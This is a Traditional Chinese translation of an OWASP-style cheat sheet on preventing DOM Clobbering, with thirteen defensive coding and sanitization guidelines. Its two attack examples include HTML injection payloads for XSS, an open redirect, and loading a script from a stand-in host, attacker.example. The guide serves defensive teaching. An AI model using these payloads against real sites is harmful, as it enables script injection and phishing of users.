# DOM Clobbering 預防 Cheat Sheet

## 簡介

[DOM Clobbering](https://domclob.xyz/domc_wiki/#overview) 是一種程式碼重用（code-reuse）、僅需注入 HTML 的攻擊。攻擊者注入 `id` 或 `name` 屬性與安全敏感變數或瀏覽器 API 名稱相同的 HTML 元素，藉此混淆網頁應用程式並覆蓋（遮蔽）其值，這些變數例如用於抓取遠端內容的變數（如 script src）。

當無法注入指令碼時，這種攻擊特別值得注意，例如指令碼被 HTML 清理器（sanitizer）過濾，或因禁止或控制指令碼執行而被緩解。在這些情況下，攻擊者仍可能把非指令碼的 HTML 標記注入網頁，並將原本安全的標記轉變為可執行的程式碼，進而達成[跨站指令碼（XSS）](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)。

**本 cheat sheet 是一份準則、安全撰碼模式與實務做法的清單，用來預防或限制 DOM Clobbering 對你的網頁應用程式造成的影響。**

## 背景

在深入了解 DOM Clobbering 之前，先複習一些基本的網頁背景知識。

當網頁載入時，瀏覽器會建立一棵 [DOM 樹](https://developer.mozilla.org/en-US/docs/Web/API/Document_Object_Model/Introduction)來表示頁面的結構與內容，而 JavaScript 程式碼對這棵樹擁有讀取與寫入的權限。

在建立 DOM 樹時，瀏覽器也會為（部分）具名的 HTML 元素在 `window` 與 `document` 物件上建立屬性。具名 HTML 元素是指具有 `id` 或 `name` 屬性的元素。例如，以下標記：

```html
<form id=x name=x></form>
```

會在 `window` 與 `document` 上建立指向該表單的具名參照。[在 `document` 上的具名存取](https://html.spec.whatwg.org/multipage/dom.html#dom-document-nameditem)需要 `name` 屬性；僅靠表單的 `id` 並不會提供該參照：

```js
var obj1 = document.getElementById('x');
var obj2 = document.x;
var obj3 = document.x;
var obj4 = window.x;
var obj5 = x; // by default, objects belong to the global Window, so x is same as window.x
console.log(
 obj1 === obj2 && obj2 === obj3 &&
 obj3 === obj4 && obj4 === obj5
); // true
```

在存取 `window` 與 `document` 物件的屬性時，具名 HTML 元素的參照會優先於內建 API 的查找，也優先於開發者在 `window` 與 `document` 上自行定義的其他屬性，這稱為[具名屬性存取（named property accesses）](https://html.spec.whatwg.org/multipage/nav-history-apis.html#named-access-on-the-window-object)。不知道這種行為的開發者，可能會把 window／document 屬性的內容用於敏感操作，例如用來抓取遠端內容的 URL，而攻擊者可以透過注入名稱衝突的標記來加以利用。與自訂屬性／變數類似，瀏覽器的內建 API 也可能被 DOM Clobbering 遮蔽。

如果攻擊者能夠將（非指令碼的）HTML 標記注入 DOM 樹，由於具名屬性存取的緣故，就可以改變網頁應用程式所依賴的變數值，導致其故障、洩漏敏感資料，或執行攻擊者控制的指令碼。DOM Clobbering 的運作方式，是利用這種（遺留的）行為，在執行環境（即 `window` 與 `document` 物件）與 JavaScript 程式碼之間造成命名空間衝突。

### 攻擊範例 1

```javascript
let redirectTo = window.redirectTo || '/profile/';
location.assign(redirectTo);
```

攻擊者可以：

- 注入標記 `<a id=redirectTo href='javascript:alert(1)'></a>` 而取得 XSS。
- 注入標記 `<a id=redirectTo href='https://phishing.example/'></a>` 而造成開放式重新導向（open redirect）。

### 攻擊範例 2

```javascript
var script = document.createElement('script');
let src = window.config.url || 'script.js';
script.src = src;
document.body.appendChild(script);
```

攻擊者可以注入標記 `<a id=config></a><a id=config name=url href='https://attacker.example/payload.js'></a>` 來載入額外的 JavaScript 程式碼，進而取得任意的用戶端程式碼執行能力。

## 準則摘要

為方便快速查閱，以下是後續將討論之準則的摘要。

|    | **準則**                                                | 說明                                                               |
|----|---------------------------------------------------------------|---------------------------------------------------------------------------|
| \# 1  | 使用 HTML 清理器                                           | [連結](#1-html-sanitization)                                              |
| \# 2  | 使用內容安全政策（Content-Security Policy）                                   | [連結](#2-content-security-policy)                                        |
| \# 3  | 凍結應用程式設定物件                                  | [連結](#3-freezing-application-configuration-objects)                                 |
| \# 4  | 驗證所有進入 DOM 樹的輸入                               | [連結](#4-validate-all-inputs-to-dom-tree)                                |
| \# 5  | 使用明確的變數宣告                            | [連結](#5-use-explicit-variable-declarations)                             |
| \# 6  | 不要使用 Document 與 Window 存放全域變數           | [連結](#6-do-not-use-document-and-window-for-global-variables)            |
| \# 7  | 驗證之前不要信任 Document 內建 API         | [連結](#7-do-not-trust-document-built-in-apis-before-validation)          |
| \# 8  | 強制執行型別檢查                                         | [連結](#8-enforce-type-checking)                                          |
| \# 9  | 使用嚴格模式                                               | [連結](#9-use-strict-mode)                                                |
| \# 10 | 套用瀏覽器功能偵測                               | [連結](#10-apply-browser-feature-detection)                               |
| \# 11 | 將變數限制在區域範圍                                | [連結](#11-limit-variables-to-local-scope)                                |
| \# 12 | 在正式環境中使用唯一的變數名稱                       | [連結](#12-use-unique-variable-names-in-production)                       |
| \# 13 | 使用封裝等物件導向程式設計技巧 | [連結](#13-use-object-oriented-programming-techniques-like-encapsulation) |

## 緩解技術

### \#1：HTML 清理

穩健的 HTML 清理器可以預防或限制 DOM Clobbering 的風險，而且有多種做法。例如：

- 完全移除像 `id` 與 `name` 這樣的具名屬性。雖然有效，但當合法功能需要具名屬性時，可能會妨礙可用性。
- 命名空間隔離，例如為具名屬性的值加上固定字串前綴，以降低命名衝突的風險。
- 動態檢查輸入標記的具名屬性是否與現有 DOM 樹發生衝突，若有衝突，就移除輸入標記的具名屬性。

OWASP 建議使用 [DOMPurify](https://github.com/cure53/DOMPurify) 或 [Sanitizer API](https://developer.mozilla.org/en-US/docs/Web/API/HTML_Sanitizer_API) 進行 HTML 清理。

#### DOMPurify 清理器

預設情況下，DOMPurify 會移除所有與**內建** API 及屬性的 clobbering 衝突（使用預設啟用的 `SANITIZE_DOM` 設定選項）。

若要同時防止自訂變數與屬性被 clobber，你需要啟用 `SANITIZE_NAMED_PROPS` 設定：

```js
var clean = DOMPurify.sanitize(dirty, {SANITIZE_NAMED_PROPS: true});
```

這會為具名屬性與 JavaScript 變數加上 `user-content-` 字串前綴，藉此隔離兩者的命名空間。

#### Sanitizer API

只在瀏覽器支援所需方法的情況下，才使用瀏覽器的 [Sanitizer API](https://developer.mozilla.org/en-US/docs/Web/API/Sanitizer/Sanitizer)。從其預設設定開始，並使用 [`removeAttribute()`](https://developer.mozilla.org/en-US/docs/Web/API/Sanitizer/removeAttribute) 明確禁止 `id` 與 `name`，該方法會從所有元素中移除該屬性：

```js
const sanitizerInstance = new Sanitizer();
sanitizerInstance.removeAttribute('id');
sanitizerInstance.removeAttribute('name');
containerDOMElement.setHTML(input, {sanitizer: sanitizerInstance});
```

此範例假設應用程式不需要在不受信任的標記中使用 `id` 或 `name` 屬性。在不支援的瀏覽器中，請使用上述的 DOMPurify 設定；不要退而求其次去插入未經清理的 HTML。

### \#2：內容安全政策（Content-Security Policy）

[內容安全政策（CSP）](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy)是一組規則，告訴瀏覽器網頁上允許載入哪些資源。藉由限制 JavaScript 檔案的來源（例如使用 [script-src](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/script-src) 指令），CSP 可以防止惡意程式碼被注入頁面。

**注意：** CSP 只能緩解**部分類型**的 DOM clobbering 攻擊，例如攻擊者透過 clobber 指令碼來源而嘗試載入新的指令碼；但如果已存在的程式碼可被濫用來執行程式碼，例如 clobber `eval()` 這類程式碼求值結構的參數，CSP 就無法緩解。

### \#3：凍結應用程式設定物件

只把 [Object.freeze()](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Object/freeze#description) 當作額外的控制措施，用於以受信任的值初始化、並保留在區域範圍內、由應用程式自己擁有的設定物件。它能防止其自有資料屬性被取代，但它是淺層的：巢狀物件與 getter 回傳的值仍然可以改變。

不要依賴凍結 `window`、`document` 或 DOM 元素來防止具名屬性被 clobber。例如，[`window` 會拒絕阻止擴充的嘗試](https://html.spec.whatwg.org/multipage/nav-history-apis.html#windowproxy-preventextensions)，所以 `Object.freeze(window)` 會拋出例外。請使用 [HTML 清理](#1-html-sanitization)與[區域變數](#11-limit-variables-to-local-scope)，來避免由攻擊者控制的具名屬性查找。

## 安全撰碼準則

透過防禦性程式設計並遵循一些撰碼模式與準則，就能避免 DOM Clobbering。

### \#4：驗證所有進入 DOM 樹的輸入

在把任何標記插入網頁的 DOM 樹之前，先清理 `id` 與 `name` 屬性（請參閱 [HTML 清理](#1-html-sanitization)）。

### \#5：使用明確的變數宣告

初始化變數時，一律使用像 `var`、`let` 或 `const` 這樣的變數宣告子，這能防止該變數被 clobber。

**注意：** 與 `var` 不同，用 `let` 宣告變數不會在 `window` 上建立屬性。因此 `window.VARNAME` 仍然可能被 clobber（假設 `VARNAME` 是該變數的名稱）。

### \#6：不要使用 Document 與 Window 存放全域變數

避免使用 `document` 與 `window` 這類物件來存放全域變數，因為它們很容易被操弄。（例如請參閱[這裡](https://domclob.xyz/domc_wiki/indicators/patterns.html#do-not-use-document-for-global-variables)）。

### \#7：驗證之前不要信任 Document 內建 API

Document 的屬性（包括內建屬性）一律會被 DOM Clobbering 遮蔽，即使是剛被指派值之後也一樣。

**提示：** 這是由所謂的[具名屬性可見性演算法（named property visibility algorithm）](https://webidl.spec.whatwg.org/#legacy-platform-object-abstract-ops)所造成，其中具名 HTML 元素的參照會優先於內建 API 與 `document` 上其他屬性的查找。

### \#8：強制執行型別檢查

在敏感操作中使用 `document` 與 `window` 的屬性之前，一律先檢查其型別，例如使用 [`instanceof`](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Operators/instanceof) 運算子。

**提示：** 當物件被 clobber 時，它會指向一個 [`Element`](https://developer.mozilla.org/en-US/docs/Web/API/Element) 實例，而這可能不是預期的型別。

### \#9：使用嚴格模式

使用 `strict` 模式來防止意外建立全域變數，並在嘗試覆寫唯讀屬性時[引發錯誤](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Errors/Read-only)。

### \#10：套用瀏覽器功能偵測

不要仰賴特定瀏覽器的功能或屬性，而是在使用某項功能之前，用功能偵測來判斷它是否受支援。這有助於防止在不支援的瀏覽器中使用這些功能時可能產生的錯誤與 DOM Clobbering。

**提示：** 在不支援的瀏覽器中，不受支援的功能 API 會表現得像未定義的變數／屬性，使它們可以被 clobber。

### \#11：將變數限制在區域範圍

全域變數比較容易被 DOM Clobbering 覆寫。盡可能使用區域變數與物件屬性。

### \#12：在正式環境中使用唯一的變數名稱

使用唯一的變數名稱，有助於防止可能導致意外覆寫的命名衝突。

### \#13：使用封裝等物件導向程式設計技巧

將變數與函式封裝在物件或類別中，有助於防止它們被覆寫。將它們設為私有後，就無法從物件外部存取，使其比較不容易受到 DOM Clobbering 影響。

## 參考資料

- [WHATWG HTML: Named Access on the Window Object](https://html.spec.whatwg.org/multipage/nav-history-apis.html#named-access-on-the-window-object)
- [DOMPurify Documentation](https://github.com/cure53/DOMPurify)
- [WHATWG Web IDL: Legacy Platform Object Abstract Operations](https://webidl.spec.whatwg.org/#legacy-platform-object-abstract-ops)
